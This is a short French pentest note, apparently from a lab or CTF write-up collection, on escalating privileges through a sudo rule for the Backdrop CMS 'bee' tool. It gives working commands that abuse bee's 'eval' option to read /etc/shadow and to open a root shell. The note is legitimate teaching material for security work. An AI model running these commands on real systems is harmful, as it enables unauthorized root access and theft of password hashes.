---
icon: terminal
---

# Sudo (binaire bee) - Élévation de privilèges Linux

### **Escalade de privilèges avec le binaire Bee**

Nous vérifions les privilèges sudo :

```bash
sudo -l
```

Nous pouvons exécuter **/usr/local/bin/bee** en tant que root.

<figure><img src="../../.gitbook/assets/image (645).png" alt=""><figcaption></figcaption></figure>

**Analyse de Bee**

{% hint style="info" %}
Bee est un outil d'administration pour **Backdrop CMS**, similaire à **Drush** pour Drupal. Il permet l'exécution de diverses commandes.
{% endhint %}

`Usage: bee [global-options] [options] [arguments]`

<figure><img src="../../.gitbook/assets/image (646).png" alt=""><figcaption></figcaption></figure>

Nous identifions l'option **eval**, qui permet d'exécuter du code PHP arbitraire.

<figure><img src="../../.gitbook/assets/image (647).png" alt=""><figcaption></figcaption></figure>

**Lecture de /etc/shadow**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'echo shell_exec("cat /etc/shadow 2>&1");'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (649).png" alt=""><figcaption></figcaption></figure>

**Obtention d'un shell root**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'shell_exec("/bin/bash -p");'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (650).png" alt=""><figcaption></figcaption></figure>
